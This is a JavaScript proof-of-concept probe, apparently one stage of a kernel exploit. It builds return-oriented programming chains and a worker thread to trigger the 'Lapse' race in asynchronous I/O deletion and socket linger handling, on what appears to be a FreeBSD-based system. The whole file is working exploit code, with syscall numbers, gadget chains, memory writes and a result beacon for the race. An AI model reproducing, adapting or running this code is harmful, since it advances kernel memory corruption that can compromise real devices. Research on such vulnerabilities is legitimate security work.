// probe192 — worker deletes ALL three sub-requests, then settle 20ms before TCP_INFO.
//
// Adds the Lapse race's worker to the validated Stage 1 setup:
//   round 0: socketpair(release) + listen socket
//   round 1: build worker chain; bind / getsockname / listen
//   round 2: client socket
//   round 3: connect / accept / SO_LINGER
//   round 4: aio_submit(MULTI_READ) / cancel / poll / close(client); thr_new
//   round 5: write(release) / sched_yield / suspend / poll(req_addr) /
//            TCP_INFO / resume
//
// Worker: read(release) -> aio_multi_delete(ids[1], 1, del_errs+4) -> done=1
//         -> thr_exit(0)
//
// Expected: del=0x0 (worker delete succeeded), poll=0x80020003 (ESRCH),
// tcp_state != 4 (the delete dropped the socket ref and the linger RST
// landed), done=0x1, sus=0x0, res=0x0.
const p192_SYS_SOCKET = 0x61;
const p192_SYS_SOCKETPAIR = 0x87;
const p192_SYS_BIND = 0x68;
const p192_SYS_CONNECT = 0x62;
const p192_SYS_ACCEPT = 0x1e;
const p192_SYS_LISTEN = 0x6a;
const p192_SYS_GETSOCKNAME = 0x20;
const p192_SYS_SETSOCKOPT = 0x69;
const p192_SYS_GETSOCKOPT = 0x76;
const p192_SYS_CLOSE = 6;
const p192_SYS_READ = 0x3;
const p192_SYS_WRITE = 0x4;
const p192_SYS_NANOSLEEP = 0xf0;
const p192_SYS_THR_EXIT = 0x1af;
const p192_SYS_SUSPEND = 0x278;
const p192_SYS_RESUME = 0x279;
const p192_SYS_SCHED_YIELD = 0x14b;
const p192_SYS_AIO_SUBMIT = 0x29d;
const p192_SYS_AIO_CANCEL = 0x29a;
const p192_SYS_AIO_POLL = 0x298;
const p192_SYS_AIO_DELETE = 0x296;
const p192_AF_INET = 2;
const p192_AF_UNIX = 1;
const p192_SOCK_STREAM = 1;
const p192_SOL_SOCKET = 0xffff;
const p192_SO_LINGER = 0x80;
const p192_IPPROTO_TCP = 6;
const p192_TCP_INFO = 0x20;
const p192_AIO_MULTI_READ = 0x1001;
const p192_THR_NEW_STUB = 0x1d470;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p192_server = 0;
let p192_linger = 0;
let p192_reqs = 0;
let p192_ids = 0;
let p192_errors = 0;
let p192_info = 0;
let p192_info_len = 0;
let p192_addr_len = 0;
let p192_release = 0;
let p192_del_errs = 0;
let p192_poll_err = 0;
let p192_done = 0;
let p192_ctid = 0;
let p192_ptid = 0;
let p192_param = 0;
let p192_tstack = 0;
let p192_tls = 0;
let p192_sus = 0;
let p192_res = 0;
let p192_listen = 0;
let p192_client = 0;
let p192_conn = 0;
let p192_ts20 = 0;
let p192_src = 0;

function p192_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p192_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}

function p192_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return 0;
  return Number(prev[index]);
}

function p192_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p192_tid_call(T, syscall, dst) {
  return [
    T.pop_rdi, p192_ctid,
    T.mov_rax_ptr_rdi, T.mov_rdi_rax,
    T.pop_rax, syscall,
    T.syscall_wrapper,
    T.pop_rdi, dst, T.store_rax,
  ];
}

function poc_prepare() {
  p192_server = malloc(16);
  p192_linger = malloc(8);
  p192_reqs = malloc(0x28 * 3);
  p192_ids = malloc(4 * 3);
  p192_errors = malloc(4 * 3);
  p192_info = malloc(0x100);
  p192_info_len = malloc(4);
  p192_addr_len = malloc(4);
  p192_release = malloc(8);
  p192_del_errs = malloc(0x10);
  p192_poll_err = malloc(4);
  p192_done = malloc(8);
  p192_ctid = malloc(8);
  p192_ptid = malloc(8);
  p192_param = malloc(0x68);
  p192_tstack = malloc(0x800);
  p192_tls = malloc(0x1000);
  p192_sus = malloc(8);
  p192_res = malloc(8);
  p192_ts20 = malloc(0x10);
  p192_src = malloc(8);

  write8(p192_server, 0);
  write8(p192_server + 1, p192_AF_INET);
  write16(p192_server + 2, 0);
  write32(p192_server + 4, 0x0100007f);
  write32(p192_linger, 1);
  write32(p192_linger + 4, 1);
  for (let i = 0; i < 3; i++) {
    write64(p192_reqs + i * 0x28 + 0x08, 1); // nbytes = 1 (blocking read)
    write64(p192_reqs + i * 0x28 + 0x10, p192_info); // buf
    write32(p192_reqs + i * 0x28 + 0x20, 0xffffffff);
    write32(p192_ids + i * 4, 0);
    write32(p192_errors + i * 4, 0);
  }
  for (let i = 0; i < 0x100; i++) write8(p192_info + i, 0);
  write32(p192_info_len, 0x100);
  write32(p192_addr_len, 16);
  write64(p192_release, 0);
  write64(p192_del_errs, 0);
  write32(p192_poll_err, 0);
  write64(p192_done, 0);
  write64(p192_ctid, 0);
  write64(p192_ptid, 0);
  write64(p192_sus, 0);
  write64(p192_res, 0);
  write64(p192_ts20, 0);
  write64(p192_ts20 + 8, 20000000);
  write8(p192_src, 0x41);

  globalThis.PROBE_OUTPUTS = [];
}

function p192_build_worker(T, read_fd) {
  const H = p192_tstack + 0x400;
  let o = H;
  const q = (v) => {
    write64(o, v);
    o += 8;
  };
  const pair = (g, v) => {
    q(g);
    q(v);
  };
  // read(read_fd, info, 1)  (blocks until the main writes)
  pair(T.pop_rax, p192_SYS_READ);
  pair(T.pop_rdi, read_fd);
  pair(T.pop_rsi, p192_info);
  pair(T.pop_rdx, 1);
  q(T.syscall_wrapper);
  // aio_multi_delete(ids, 3, del_errs) — full object delete
  pair(T.pop_rax, p192_SYS_AIO_DELETE);
  pair(T.pop_rdi, p192_ids);
  pair(T.pop_rsi, 3);
  pair(T.pop_rdx, p192_del_errs);
  q(T.syscall_wrapper);
  // done = 1
  pair(T.pop_rax, 1);
  pair(T.pop_rdi, p192_done);
  q(T.store_rax);
  // thr_exit(0)
  pair(T.pop_rax, p192_SYS_THR_EXIT);
  pair(T.pop_rdi, 0);
  q(T.syscall_wrapper);

  for (let i = 0; i < 0x68; i++) write8(p192_param + i, 0);
  write64(p192_param + 0x00, T.pop_rax);
  write64(p192_param + 0x08, 0);
  write64(p192_param + 0x10, p192_tstack);
  write64(p192_param + 0x18, 0x400);
  write64(p192_param + 0x20, p192_tls);
  write64(p192_param + 0x28, 0);
  write64(p192_param + 0x30, p192_ctid);
  write64(p192_param + 0x38, p192_ptid);
  write32(p192_param + 0x40, 0);
  write64(p192_param + 0x48, 0);
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const base = native_context.stage.backing;

  if (round === 0) {
    return [
      { rax: p192_SYS_SOCKETPAIR, address: T.syscall_wrapper, args: [p192_AF_UNIX, p192_SOCK_STREAM, 0, p192_release], tag: 'release_pair' },
      { rax: p192_SYS_SOCKET, address: T.syscall_wrapper, args: [p192_AF_INET, p192_SOCK_STREAM, 0], tag: 'listen_sock' },
    ];
  }

  if (round === 1) {
    p192_listen = p192_prev(2);
    const read_fd = stage_view.getUint32(p192_release - base, true);
    p192_build_worker(T, read_fd);
    return [
      { rax: p192_SYS_BIND, address: T.syscall_wrapper, args: [p192_listen, p192_server, 16], tag: 'bind' },
      { rax: p192_SYS_GETSOCKNAME, address: T.syscall_wrapper, args: [p192_listen, p192_server, p192_addr_len], tag: 'getsockname' },
      { rax: p192_SYS_LISTEN, address: T.syscall_wrapper, args: [p192_listen, 1], tag: 'listen' },
    ];
  }

  if (round === 2) {
    return [{ rax: p192_SYS_SOCKET, address: T.syscall_wrapper, args: [p192_AF_INET, p192_SOCK_STREAM, 0], tag: 'client_sock' }];
  }

  if (round === 3) {
    p192_client = p192_prev(1);
    return [
      { rax: p192_SYS_CONNECT, address: T.syscall_wrapper, args: [p192_client, p192_server, 16], tag: 'connect' },
      { rax: p192_SYS_ACCEPT, address: T.syscall_wrapper, args: [p192_listen, 0, 0], tag: 'accept' },
      { rax: p192_SYS_SETSOCKOPT, address: T.syscall_wrapper, args: [p192_client, p192_SOL_SOCKET, p192_SO_LINGER, p192_linger, 8], tag: 'linger' },
    ];
  }

  if (round === 4) {
    p192_conn = p192_prev(2);
    write32(p192_reqs + 2 * 0x28 + 0x20, p192_client);
    return [
      { rax: p192_SYS_AIO_SUBMIT, address: T.syscall_wrapper, args: [p192_AIO_MULTI_READ, p192_reqs, 3, 3, p192_ids], tag: 'aio_submit' },
      { rax: p192_SYS_AIO_CANCEL, address: T.syscall_wrapper, args: [p192_ids, 3, p192_errors], tag: 'aio_cancel' },
      { rax: p192_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p192_ids, 3, p192_errors], tag: 'aio_poll' },
      { rax: p192_SYS_CLOSE, address: T.syscall_wrapper, args: [p192_client], tag: 'close_client' },
      { address: Number(T.errno_fn) - OFFSETS.lk_errno + p192_THR_NEW_STUB, args: [p192_param, 0x68], tag: 'thr_new' },
      { rax: p192_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p192_ts20, 0], tag: 'warmup20' },
    ];
  }

  const write_fd = stage_view.getUint32(p192_release - base + 4, true);
  write32(p192_info_len, 0x100);
  write32(p192_poll_err, 0);
  return [
    { rax: p192_SYS_WRITE, address: T.syscall_wrapper, args: [write_fd, p192_src, 1], tag: 'release' },
    { rax: p192_SYS_SCHED_YIELD, address: T.syscall_wrapper, args: [], tag: 'yield' },
    { raw: p192_tid_call(T, p192_SYS_SUSPEND, p192_sus), tag: 'suspend' },
    { rax: p192_SYS_NANOSLEEP, address: T.syscall_wrapper, args: [p192_ts20, 0], tag: 'settle20' },
    { rax: p192_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p192_ids, 1, p192_poll_err], tag: 'poll_req' },
    { rax: p192_SYS_GETSOCKOPT, address: T.syscall_wrapper, args: [p192_conn, p192_IPPROTO_TCP, p192_TCP_INFO, p192_info, p192_info_len], tag: 'tcp_info' },
    { raw: p192_tid_call(T, p192_SYS_RESUME, p192_res), tag: 'resume' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon(
    'P192',
    `listen=${p192_listen}|client=${p192_client}|conn=${p192_conn}|ids=${p192_u32(p192_ids).toString(16)},${p192_u32(p192_ids + 4).toString(16)},${p192_u32(p192_ids + 8).toString(16)}|errs=${p192_u32(p192_errors).toString(16)},${p192_u32(p192_errors + 4).toString(16)},${p192_u32(p192_errors + 8).toString(16)}|del=0x${p192_u32(p192_del_errs).toString(16)},0x${p192_u32(p192_del_errs + 4).toString(16)}|poll=0x${p192_u32(p192_poll_err).toString(16)}|tcp_state=${p192_u32(p192_info)}|done=0x${p192_u64(p192_done).toString(16)}|sus=0x${p192_u64(p192_sus).toString(16)}|res=0x${p192_u64(p192_res).toString(16)}`,
  );
}
